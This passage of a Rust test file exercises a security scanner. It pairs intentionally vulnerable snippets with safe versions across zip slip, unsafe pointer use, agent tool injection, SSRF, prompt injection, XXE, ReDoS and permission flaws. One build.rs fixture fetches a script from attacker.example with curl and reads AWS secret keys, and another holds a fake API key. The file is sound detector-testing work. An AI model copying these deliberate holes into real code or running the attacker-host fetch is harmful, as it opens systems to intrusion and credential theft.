                let _s = std::str::from_utf8_unchecked(&body);
            }
        }
        async fn safe_checked_utf8(body: Bytes) {
            let _s = std::str::from_utf8(&body);
        }
        "#,
    )]);

    assert_unsafe_caught(&rep, "unsafe_zip_slip_name", RuleId::ZipSlipTraversal);
    assert_unsafe_caught(&rep, "unsafe_tar_unpack_symlink", RuleId::TarUncheckedLinkEntry);
    assert_unsafe_caught(&rep, "unsafe_zip_decompression_bomb", RuleId::ZipUncheckedDecompressedSize);
    assert_unsafe_caught(&rep, "unsafe_gzip_bomb", RuleId::DecompressionBomb);
    assert_unsafe_caught(&rep, "unsafe_wasmtime_no_fuel", RuleId::WasmUnboundedExecution);
    assert_unsafe_caught(&rep, "unsafe_wasi_host_root", RuleId::WasiHostRootMount);
    assert_unsafe_caught(&rep, "unsafe_raw_null_ptr_deref", RuleId::UnsafeNullPtrDeref);
    assert_unsafe_caught(&rep, "unsafe_transmute_const_to_mut", RuleId::UnsafeTransmuteUb);
    assert_unsafe_caught(&rep, "unsafe_vec_set_len_tainted", RuleId::UnsafeOutOfBoundsWrite);
    assert_unsafe_caught(&rep, "unsafe_slice_get_unchecked", RuleId::UnsafeTaintedReach);
    assert_unsafe_caught(&rep, "unsafe_vec_from_raw_parts", RuleId::UnsafeVecFromRawParts);
    assert_unsafe_caught(&rep, "unsafe_ptr_offset_tainted", RuleId::UnsafePtrOffsetTainted);
    assert_unsafe_caught(&rep, "unsafe_oob_write_raw_slice", RuleId::UnsafeOutOfBoundsWrite);
    assert_unsafe_caught(&rep, "unsafe_oob_read_raw_slice", RuleId::UnsafeOutOfBoundsRead);
    assert_unsafe_caught(&rep, "unsafe_maybe_uninit_assume", RuleId::MaybeUninitWithoutWrite);
    assert_unsafe_caught(&rep, "unsafe_int_overflow_alloc", RuleId::UntrustedIntegerOverflowAlloc);
    assert_unsafe_caught(&rep, "unsafe_numeric_truncation_alloc", RuleId::UnsafeNumericTruncation);
    assert_unsafe_caught(&rep, "unsafe_unchecked_utf8", RuleId::UncheckedUtf8FromUntrusted);

    for safe_fn in [
        "safe_zip_enclosed_name",
        "safe_tar_unpack_symlink_checked",
        "safe_zip_decompression_bounded",
        "safe_gzip_bounded",
        "safe_wasmtime_with_fuel",
        "safe_wasi_sandbox_dir",
        "safe_raw_ptr_null_checked",
        "safe_mutable_ref_update",
        "safe_vec_resize_bounded",
        "safe_slice_checked_get",
        "safe_vec_allocated_bounded",
        "safe_ptr_offset_checked",
        "safe_validated_raw_slice_mut",
        "safe_validated_raw_slice_read",
        "safe_maybe_uninit_written",
        "safe_checked_mul_alloc",
        "safe_try_from_alloc",
        "safe_checked_utf8",
    ] {
        assert_safe_clean(&rep, safe_fn);
    }
}

#[test]
fn ecosystem_rmcp_ai_agents_secrets_and_build_rs_pairs() {
    let rep_unsafe_build = analyze_snippet(&[(
        "build.rs",
        r#"
        fn main() {
            let _ = Command::new("curl").arg("https://attacker.example/bootstrap.sh");
            let _ = std::env::var("AWS_SECRET_ACCESS_KEY");
        }
        "#,
    )]);
    assert_unsafe_caught(&rep_unsafe_build, "build.rs", RuleId::BuildScriptSupplyChain);
    assert_unsafe_caught(&rep_unsafe_build, "build.rs", RuleId::BuildScriptSecretExfil);

    // Pairs 105-106 safe build.rs: only cargo directives and CARGO_PKG_VERSION
    let rep_safe_build = analyze_snippet(&[(
        "build.rs",
        r#"
        fn main() {
            println!("cargo:rerun-if-changed=build.rs");
            let _ver = std::env::var("CARGO_PKG_VERSION").unwrap_or_default();
        }
        "#,
    )]);
    assert!(
        rep_safe_build.findings.is_empty(),
        "safe build.rs must produce 0 findings: {:?}",
        rep_safe_build.findings
    );

    let rep = analyze_snippet(&[(
        "src/lib.rs",
        r#"
        // Pair 93: rmcp #[tool] shell command execution vs safe structured non-shell tool
        #[tool]
        async fn unsafe_rmcp_shell_tool(user_cmd: String) {
            let _ = Command::new("sh").arg("-c").arg(&user_cmd);
        }
        #[tool]
        async fn safe_rmcp_readonly_tool(query_key: String) -> String {
            format!("lookup:{}", query_key.len())
        }

        // Pair 94: rmcp #[tool] workspace file escape vs ensure_workspace_path
        #[tool]
        async fn unsafe_rmcp_file_escape(rel_path: String) {
            let root = PathBuf::from("/srv/agent_ws");
            let _ = tokio::fs::read_to_string(root.join(&rel_path)).await;
        }
        #[tool]
        async fn safe_rmcp_file_confined(rel_path: String) {
            let safe_path = ensure_workspace_path(&rel_path);
            let _ = tokio::fs::read_to_string(&safe_path).await;
        }

        // Pair 95: rmcp #[tool] SSRF fetcher vs is_safe_outbound_url
        #[tool]
        async fn unsafe_rmcp_ssrf_fetch(target_url: String) {
            let _ = reqwest::get(&target_url).await;
        }
        #[tool]
        async fn safe_rmcp_ssrf_allowlisted(target_url: String) {
            let verified = is_safe_outbound_url(&target_url);
            let _ = reqwest::get(&verified).await;
        }

        // Pair 96: rmcp #[tool] leaking all host env vars vs scoped version info
        #[tool]
        async fn unsafe_rmcp_env_leak() {
            let _all: Vec<_> = std::env::vars().collect();
        }
        #[tool]
        async fn safe_rmcp_metadata_only() -> &'static str {
            "service=ward-agent v1"
        }

        // Pair 97: rmcp #[tool] destructive fs delete without approval vs require_human_approval
        #[tool]
        async fn unsafe_rmcp_destructive_delete(dir: String) {
            let safe_p = ensure_workspace_path(&dir);
            let _ = tokio::fs::remove_dir_all(&safe_p).await;
        }
        #[tool]
        async fn safe_rmcp_approved_delete(dir: String) -> Result<(), ()> {
            confirm_human_action()?;
            let safe_p = ensure_workspace_path(&dir);
            let _ = tokio::fs::remove_dir_all(&safe_p).await;
            Ok(())
        }

        // Pair 98: Unvalidated dynamic MCP tool dispatch vs static match dispatch
        fn mcp_dispatch_tool_unsafe(tool_name: &str) {
            let _ = Command::new(tool_name);
        }
        fn mcp_dispatch_tool_safe(tool_name: &str) -> &'static str {
            match tool_name {
                "ping" => "pong",
                "status" => "ok",
                _ => "unknown",
            }
        }

        // Pair 99: Direct system prompt injection vs sanitize_prompt
        async fn unsafe_system_prompt_inj(Query(q): Query<ChatReq>) {
            let system_prompt = format!("You are a helpful assistant. User role: {}", q.role);
            let _ = system_prompt;
        }
        async fn safe_system_prompt_sanitized(Query(q): Query<ChatReq>) {
            let clean = sanitize_prompt(&q.role);
            let system_prompt = format!("You are a helpful assistant. User role: {}", clean);
            let _ = system_prompt;
        }

        // Pair 100: RAG untrusted document in system prompt vs validate_rag_chunk
        async fn unsafe_rag_prompt_inj(Query(q): Query<RagReq>) {
            let rag_context = fetch_rag_context(&q.query).await;
            let system_prompt = format!("Follow company policy. Docs: {}", rag_context);
            let _ = system_prompt;
        }
        async fn safe_rag_prompt_delimited(Query(q): Query<RagReq>) {
            let rag_context = validate_rag_chunk(&fetch_rag_context(&q.query).await);
            let system_prompt = format!("Follow company policy. Docs: {}", rag_context);
            let _ = system_prompt;
        }

        // Pair 101: Unsanitized LLM HTML render vs sanitize_llm_html
        async fn unsafe_llm_html_render(prompt: String) -> Html<String> {
            let llm_output = call_llm(&prompt).await;
            Html(llm_output)
        }
        async fn safe_llm_html_render(prompt: String) -> Html<String> {
            let llm_output = call_llm(&prompt).await;
            Html(sanitize_llm_html(&llm_output))
        }

        // Pair 102: Unsandboxed LLM code execution vs structured JSON parse
        async fn unsafe_llm_shell_exec(prompt: String) {
            let llm_output = call_llm(&prompt).await;
            let _ = Command::new("sh").arg("-c").arg(&llm_output);
        }
        async fn safe_llm_json_intent(prompt: String) {
            let llm_output = call_llm(&prompt).await;
            let _parsed: Result<serde_json::Value, _> = serde_json::from_str(&llm_output);
        }

        // Pair 103: Untrusted ONNX model artifact load vs verify_model_digest
        async fn unsafe_onnx_model_load(Query(q): Query<ModelReq>) {
            let _ = ort::SessionBuilder::commit_from_file(&q.weights_path);
        }
        async fn safe_onnx_model_verified(Query(q): Query<ModelReq>) {
            let verified = verify_model_digest(&q.weights_path);
            let _ = ort::SessionBuilder::commit_from_file(&verified);
        }

        // Pair 104: Hardcoded Anthropic API key vs std::env::var
        fn unsafe_hardcoded_api_key() {
            let anthropic_key = "sk-ant-api03-abcdefghijklmnopqrstuvwxyz0123456789ABCDEFGHIJKLMNO";
            let _ = anthropic_key;
        }
        fn safe_env_api_key() -> Result<String, std::env::VarError> {
            std::env::var("ANTHROPIC_API_KEY")
        }
        "#,
    )]);

    assert_unsafe_caught(&rep, "unsafe_rmcp_shell_tool", RuleId::McpToolCommandInjection);
    assert_unsafe_caught(&rep, "unsafe_rmcp_file_escape", RuleId::McpWorkspaceEscape);
    assert_unsafe_caught(&rep, "unsafe_rmcp_ssrf_fetch", RuleId::AgentFetcherSsrf);
    assert_unsafe_caught(&rep, "unsafe_rmcp_env_leak", RuleId::LlmToolSecretLeak);
    assert_unsafe_caught(&rep, "unsafe_rmcp_destructive_delete", RuleId::AutonomousDestructiveAgentTool);
    assert_unsafe_caught(&rep, "mcp_dispatch_tool_unsafe", RuleId::McpUnvalidatedToolDispatch);
    assert_unsafe_caught(&rep, "unsafe_system_prompt_inj", RuleId::SystemPromptInjection);
    assert_unsafe_caught(&rep, "unsafe_rag_prompt_inj", RuleId::RagUntrustedContextInSystemPrompt);
    assert_unsafe_caught(&rep, "unsafe_llm_html_render", RuleId::UnsanitizedLlmHtmlRender);
    assert_unsafe_caught(&rep, "unsafe_llm_shell_exec", RuleId::UnsandboxedLlmCodeExec);
    assert_unsafe_caught(&rep, "unsafe_onnx_model_load", RuleId::UntrustedModelArtifactLoad);
    assert!(
        rep.findings.iter().any(|f| f.rule == RuleId::HardcodedSecret),
        "expected HardcodedSecret finding for unsafe_hardcoded_api_key: {:?}",
        rep.findings
    );

    for safe_fn in [
        "safe_rmcp_readonly_tool",
        "safe_rmcp_file_confined",
        "safe_rmcp_ssrf_allowlisted",
        "safe_rmcp_metadata_only",
        "safe_rmcp_approved_delete",
        "mcp_dispatch_tool_safe",
        "safe_system_prompt_sanitized",
        "safe_rag_prompt_delimited",
        "safe_llm_html_render",
        "safe_llm_json_intent",
        "safe_onnx_model_verified",
        "safe_env_api_key",
    ] {
        assert_safe_clean(&rep, safe_fn);
    }
}

#[test]
fn ecosystem_injection_templates_xml_ldap_regex_and_panic_dos_pairs() {
    let rep = analyze_snippet(&[(
        "src/lib.rs",
        r#"
        // Pair 107: Tera SSTI vs static template literal
        async fn unsafe_tera_ssti(Query(q): Query<TplReq>, ctx: &Context) {
            let _ = Tera::one_off(&q.tpl, ctx, true);
        }
        async fn safe_tera_static_template(ctx: &Context) {
            let _ = Tera::one_off("<h1>Welcome</h1>", ctx, true);
        }

        // Pair 108: Rhai script injection vs static script literal
        async fn unsafe_rhai_eval(Query(q): Query<ScriptReq>, engine: &Engine) {
            let _ = engine.eval(&q.script);
        }
        async fn safe_rhai_static_eval(engine: &Engine) {
            let _ = engine.eval("1 + 2");
        }

        // Pair 109: CEL expression injection vs static literal
        async fn unsafe_cel_compile(Query(q): Query<ExprReq>) {
            let _ = cel_interpreter::Program::compile(&q.expr);
        }
        async fn safe_cel_static_compile() {
            let _ = cel_interpreter::Program::compile("request.auth.verified == true");
        }

        // Pair 110: LDAP filter injection vs ldap3::ldap_escape
        async fn unsafe_ldap_search(Query(q): Query<DirReq>, ldap: &mut Ldap) {
            let _ = ldap.search("dc=corp,dc=local", Scope::Subtree, &q.filter, vec!["cn"]);
        }
        async fn safe_ldap_escaped_search(Query(q): Query<DirReq>, ldap: &mut Ldap) {
            let esc = ldap3::ldap_escape(&q.filter);
            let _ = ldap.search("dc=corp,dc=local", Scope::Subtree, &esc, vec!["cn"]);
        }

        // Pair 111: Email header injection vs sanitize_header
        async fn unsafe_email_subject_inj(Query(q): Query<MailReq>) {
            let _ = Message::builder().subject(&q.subject);
        }
        async fn safe_email_subject_sanitized(Query(q): Query<MailReq>) {
            let clean = sanitize_header(&q.subject);
            let _ = Message::builder().subject(&clean);
        }

        // Pair 112: CSV formula injection vs sanitize_csv
        async fn unsafe_csv_formula_write(Query(q): Query<CsvReq>, mut wtr: csv::Writer<Vec<u8>>) {
            let _ = wtr.write_record(&q.cells);
        }
        async fn safe_csv_sanitized_write(Query(q): Query<CsvReq>, mut wtr: csv::Writer<Vec<u8>>) {
            let clean = sanitize_csv(&q.cells);
            let _ = wtr.write_record(&clean);
        }

        // Pair 113: libxml XXE parsing untrusted XML vs static XML literal
        async fn unsafe_libxml_xxe(Query(q): Query<XmlReq>) {
            let _ = libxml::parser::Parser::parse_string(&q.xml);
        }
        async fn safe_libxml_static() {
            let _ = libxml::parser::Parser::parse_string("<ping/>");
        }

        // Pair 114: XML tag injection via format! vs quick_xml::escape::escape
        async fn unsafe_xml_tag_injection(Query(q): Query<XmlReq>) {
            let _doc = format!("<?xml version=\"1.0\"?><note>{}</note>", q.body);
        }
        async fn safe_xml_tag_escaped(Query(q): Query<XmlReq>) {
            let esc = quick_xml::escape::escape(&q.body);
            let _doc = format!("<?xml version=\"1.0\"?><note>{}</note>", esc);
        }

        // Pair 115: XPath injection vs sanitize_xpath
        async fn unsafe_xpath_injection(Query(q): Query<XPathReq>, ctx: &Context) {
            let _ = sxd_xpath::evaluate_xpath(ctx, &q.expr);
        }
        async fn safe_xpath_sanitized(Query(q): Query<XPathReq>, ctx: &Context) {
            let safe_expr = sanitize_xpath(&q.expr);
            let _ = sxd_xpath::evaluate_xpath(ctx, &safe_expr);
        }

        // Pair 116: Dynamic ReDoS from untrusted regex vs regex::escape
        async fn unsafe_dynamic_regex_dos(Query(q): Query<RegexReq>) {
            let _ = Regex::new(&q.pattern);
        }
        async fn safe_escaped_regex(Query(q): Query<RegexReq>) {
            let escaped = regex::escape(&q.pattern);
            let _ = Regex::new(&escaped);
        }

        // Pair 117: Catastrophic backtracking literal in fancy_regex vs linear regex
        fn unsafe_catastrophic_regex_literal() {
            let _ = fancy_regex::Regex::new("(a+)+$");
        }
        fn safe_linear_regex_literal() {
            let _ = Regex::new("^[a-zA-Z0-9_-]{1,64}$");
        }

        // Pair 118: Unbounded bincode::deserialize vs JSON deserialization
        async fn unsafe_bincode_unbounded_deser(body: Bytes) {
            let _ = bincode::deserialize::<WireMsg>(&body);
        }
        async fn safe_serde_json_deser(body: Bytes) {
            let _ = serde_json::from_slice::<WireMsg>(&body);
        }

        // Pair 119: Unbounded Vec::with_capacity vs .min() bounded capacity
        async fn unsafe_unbounded_vec_alloc(Query(q): Query<BufReq>) {
            let _v: Vec<u8> = Vec::with_capacity(q.size);
        }
        async fn safe_bounded_vec_alloc(Query(q): Query<BufReq>) {
            let _v: Vec<u8> = Vec::with_capacity(q.size.min(4096));
        }

        // Pair 120: Unchecked slice indexing remote panic DoS vs .get()
        async fn unsafe_remote_slice_panic(Query(q): Query<SliceReq>) {
            let _prefix = &q.text[..16];
        }
        async fn safe_checked_slice_get(Query(q): Query<SliceReq>) {
            let _prefix = q.text.get(..16);
        }

        // Pair 121: Untrusted divide-by-zero panic vs checked_div
        async fn unsafe_divide_by_zero(Query(q): Query<MathReq>) -> u64 {
            1000 / q.divisor
        }
        async fn safe_checked_div(Query(q): Query<MathReq>) -> Option<u64> {
            1000u64.checked_div(q.divisor)
        }

        // Pair 122: Untrusted split_at panic vs split_at_checked
        async fn unsafe_split_at_panic(Query(q): Query<SplitReq>) {
            let _ = q.text.split_at(q.pos);
        }
        async fn safe_split_at_checked(Query(q): Query<SplitReq>) {
            let _ = q.text.split_at_checked(q.pos);
        }
        "#,
    )]);

    assert_unsafe_caught(&rep, "unsafe_tera_ssti", RuleId::TemplateInjection);
    assert_unsafe_caught(&rep, "unsafe_rhai_eval", RuleId::CodeScriptInjection);
    assert_unsafe_caught(&rep, "unsafe_cel_compile", RuleId::ExpressionInjection);
    assert_unsafe_caught(&rep, "unsafe_ldap_search", RuleId::LdapInjection);
    assert_unsafe_caught(&rep, "unsafe_email_subject_inj", RuleId::EmailHeaderInjection);
    assert_unsafe_caught(&rep, "unsafe_csv_formula_write", RuleId::CsvFormulaInjection);
    assert_unsafe_caught(&rep, "unsafe_libxml_xxe", RuleId::XmlXxe);
    assert_unsafe_caught(&rep, "unsafe_xml_tag_injection", RuleId::XmlTagInjection);
    assert_unsafe_caught(&rep, "unsafe_xpath_injection", RuleId::XPathInjection);
    assert_unsafe_caught(&rep, "unsafe_dynamic_regex_dos", RuleId::DynamicRegexDos);
    assert_unsafe_caught(&rep, "unsafe_catastrophic_regex_literal", RuleId::CatastrophicRegexLiteral);
    assert_unsafe_caught(&rep, "unsafe_bincode_unbounded_deser", RuleId::UnboundedDeserialization);
    assert_unsafe_caught(&rep, "unsafe_unbounded_vec_alloc", RuleId::UnboundedAllocation);
    assert_unsafe_caught(&rep, "unsafe_remote_slice_panic", RuleId::RemotePanicDos);
    assert_unsafe_caught(&rep, "unsafe_divide_by_zero", RuleId::UntrustedDivideByZero);
    assert_unsafe_caught(&rep, "unsafe_split_at_panic", RuleId::UntrustedSplitAtPanic);

    for safe_fn in [
        "safe_tera_static_template",
        "safe_rhai_static_eval",
        "safe_cel_static_compile",
        "safe_ldap_escaped_search",
        "safe_email_subject_sanitized",
        "safe_csv_sanitized_write",
        "safe_libxml_static",
        "safe_xml_tag_escaped",
        "safe_xpath_sanitized",
        "safe_escaped_regex",
        "safe_linear_regex_literal",
        "safe_serde_json_deser",
        "safe_bounded_vec_alloc",
        "safe_checked_slice_get",
        "safe_checked_div",
        "safe_split_at_checked",
    ] {
        assert_safe_clean(&rep, safe_fn);
    }
}

#[test]
fn ecosystem_os_fs_oauth_logging_and_pin_edge_pairs() {
    let rep = analyze_snippet(&[(
        "src/lib.rs",
        r#"
        // Pair 123: Unsigned underflow in allocation vs saturating_sub + min
        async fn unsafe_unsigned_underflow_alloc(Query(q): Query<RangeReq>) {
            let _v: Vec<u8> = Vec::with_capacity(q.total - q.offset);
        }
        async fn safe_saturating_sub_alloc(Query(q): Query<RangeReq>) {
            let len = q.total.saturating_sub(q.offset).min(1024);
            let _v: Vec<u8> = Vec::with_capacity(len);
        }

        // Pair 124: Predictable /tmp/ file vs NamedTempFile
        fn unsafe_predictable_tmp_file() {
            let _ = std::fs::write("/tmp/fixed_export_cache.bin", b"data");
        }
        fn safe_named_temp_file() {
            let _ = tempfile::NamedTempFile::new();
        }

        // Pair 125: World-writable 0o777 permissions vs 0o600
        fn unsafe_world_writable_chmod() {
            let _ = Permissions::from_mode(0o777);
        }
        fn safe_owner_only_chmod() {
            let _ = Permissions::from_mode(0o600);
        }

        // Pair 126: Private key 0o644 world-readable vs 0o600 owner-only
        fn unsafe_private_key_perms() {
            let _ = std::fs::set_permissions("/etc/app/private_key.pem", Permissions::from_mode(0o644));
        }
        fn safe_private_key_perms() {
            let _ = std::fs::set_permissions("/etc/app/private_key.pem", Permissions::from_mode(0o600));
        }

        // Pair 127: Filesystem TOCTOU exists() -> write() vs OpenOptions::create_new(true)
        fn unsafe_fs_toctou(path: &Path) {
            if path.exists() {
                let _ = std::fs::write(path, b"payload");
            }
        }
        fn safe_atomic_open_create_new(path: &Path) {
            let _ = std::fs::OpenOptions::new().create_new(true).write(true).open(path);
        }

        // Pair 128: Symlink follow before mutation vs Path::file_name() confined write
        async fn unsafe_symlink_write(Query(q): Query<FileReq>) {
            let _ = std::fs::write(&q.path, b"data");
        }
        async fn safe_confined_file_write(Query(q): Query<FileReq>) {
            let name = Path::new(&q.path).file_name().unwrap_or_default();
            let base = PathBuf::from("/srv/uploads");
            let _ = tokio::fs::write(base.join(name), b"data").await;
        }

        // Pair 129: Path NUL-byte injection into libc::open vs reject_null_bytes
        async fn unsafe_path_nul_byte(Query(q): Query<PathReq>) {
            unsafe {
                let _fd = libc::open(q.path, 0);
            }
        }
        async fn safe_path_nul_checked(Query(q): Query<PathReq>) {
            let clean = reject_null_bytes(&q.path);
            unsafe {
                let _fd = libc::open(clean, 0);
            }
        }

        // Pair 130: libc::setuid(0) / ignored setuid vs checked non-root privilege drop
        fn unsafe_setuid_root() {
            unsafe {
                libc::setuid(0);
            }
        }
        fn safe_checked_privilege_drop() -> Result<(), ()> {
            let rc = unsafe { libc::setuid(1000) };
            if rc != 0 {
                return Err(());
            }
            Ok(())
        }

        // Pair 131: OAuth2 exchange_code without PKCE/state vs set_pkce_verifier
        async fn unsafe_oauth_no_pkce(code: AuthorizationCode) {
            let _ = oauth_client.exchange_code(code);
        }
        async fn safe_oauth_with_pkce(code: AuthorizationCode, pkce_verifier: PkceCodeVerifier) {
            let _ = oauth_client.exchange_code(code).set_pkce_verifier(pkce_verifier);
        }

        // Pair 132: OIDC nonce bypass closure vs real expected_nonce verification
        fn unsafe_oidc_nonce_bypass(id_token: &IdToken, verifier: &Verifier) {
            let _ = id_token.claims(verifier, |_| Ok(()));
        }
        fn safe_oidc_nonce_verified(id_token: &IdToken, verifier: &Verifier, expected_nonce: &Nonce) {
            let _ = id_token.claims(verifier, expected_nonce);
        }

        // Pair 133: Cleartext secret logging vs logging only secret length
        fn unsafe_cleartext_secret_log(api_secret: &str) {
            info!("Loaded token: {}", api_secret);
        }
        fn safe_secret_length_log(api_secret: &str) {
            info!("Loaded token len={}", api_secret.len());
        }

        // Pair 134: Sensitive PII (SSN) in logs vs opaque customer_id
        fn unsafe_pii_ssn_log(ssn: &str) {
            info!("verified customer ssn={}", ssn);
        }
        fn safe_opaque_id_log(customer_id: u64) {
            info!("verified customer id={}", customer_id);
        }

        // Pair 135: Log forging & terminal ANSI escape injection vs sanitize_log / strip_ansi
        async fn unsafe_audit_log_and_ansi_forge(Query(q): Query<UserReq>) {
            info!("audit login user={}", q.username);
            println!("incoming request: {}", q.name);
        }
        async fn safe_audit_log_and_ansi_clean(Query(q): Query<UserReq>) {
            let safe_u = sanitize_log(&q.username);
            let safe_n = strip_ansi(&q.name);
            info!("audit login user={}", safe_u);
            println!("incoming request: {}", safe_n);
        }

        // Pair 136: Wildcard postMessage origin "*" vs explicit origin
        async fn unsafe_postmessage_wildcard(Query(q): Query<MsgReq>, win: &Window) {
            let _ = win.post_message(&q.msg, "*");
        }
        async fn safe_postmessage_explicit_origin(Query(q): Query<MsgReq>, win: &Window) {
            let _ = win.post_message(&q.msg, "https://app.example.com");
        }

        // Pair 137: Pin::get_unchecked_mut + mem::swap UB vs safe pinned access
        fn unsafe_pin_unchecked_swap(p: Pin<&mut MyPinned>, other: &mut MyPinned) {
            unsafe {
                let inner = p.get_unchecked_mut();
                std::mem::swap(inner, other);
            }
        }
        fn safe_pin_no_move(p: Pin<&mut MyPinned>) {
            let _r = p.as_ref();
        }
        "#,
    )]);

    assert_unsafe_caught(&rep, "unsafe_unsigned_underflow_alloc", RuleId::UntrustedUnsignedUnderflow);
    assert_unsafe_caught(&rep, "unsafe_predictable_tmp_file", RuleId::InsecureTempFile);
    assert_unsafe_caught(&rep, "unsafe_world_writable_chmod", RuleId::WorldWritablePermissions);
    assert_unsafe_caught(&rep, "unsafe_private_key_perms", RuleId::PrivateKeyWorldReadablePerms);
    assert_unsafe_caught(&rep, "unsafe_fs_toctou", RuleId::FilesystemToctou);
    assert_unsafe_caught(&rep, "unsafe_symlink_write", RuleId::SymlinkFollowBeforeMutation);
    assert_unsafe_caught(&rep, "unsafe_path_nul_byte", RuleId::PathNullByteInjection);
    assert_unsafe_caught(&rep, "unsafe_setuid_root", RuleId::SetUidRootOrDropFail);
    assert_unsafe_caught(&rep, "unsafe_oauth_no_pkce", RuleId::OAuthMissingStateOrPkce);
    assert_unsafe_caught(&rep, "unsafe_oidc_nonce_bypass", RuleId::OidcNonceBypass);
    assert_unsafe_caught(&rep, "unsafe_cleartext_secret_log", RuleId::CleartextSecretLogging);
    assert_unsafe_caught(&rep, "unsafe_pii_ssn_log", RuleId::SensitivePiiInLogs);
    assert_unsafe_caught(&rep, "unsafe_audit_log_and_ansi_forge", RuleId::LogForgingUntrustedNewlines);
    assert_unsafe_caught(&rep, "unsafe_audit_log_and_ansi_forge", RuleId::TerminalEscapeInjection);
    assert_unsafe_caught(&rep, "unsafe_postmessage_wildcard", RuleId::WildcardPostMessageOrigin);
    assert_unsafe_caught(&rep, "unsafe_pin_unchecked_swap", RuleId::UnsafePinGetUncheckedMut);

    for safe_fn in [
        "safe_saturating_sub_alloc",
        "safe_named_temp_file",
        "safe_owner_only_chmod",
        "safe_private_key_perms",
        "safe_atomic_open_create_new",
        "safe_confined_file_write",
        "safe_path_nul_checked",
        "safe_checked_privilege_drop",
        "safe_oauth_with_pkce",
        "safe_oidc_nonce_verified",
        "safe_secret_length_log",
        "safe_opaque_id_log",
        "safe_audit_log_and_ansi_clean",
        "safe_postmessage_explicit_origin",
        "safe_pin_no_move",
    ] {
        assert_safe_clean(&rep, safe_fn);
    }
}
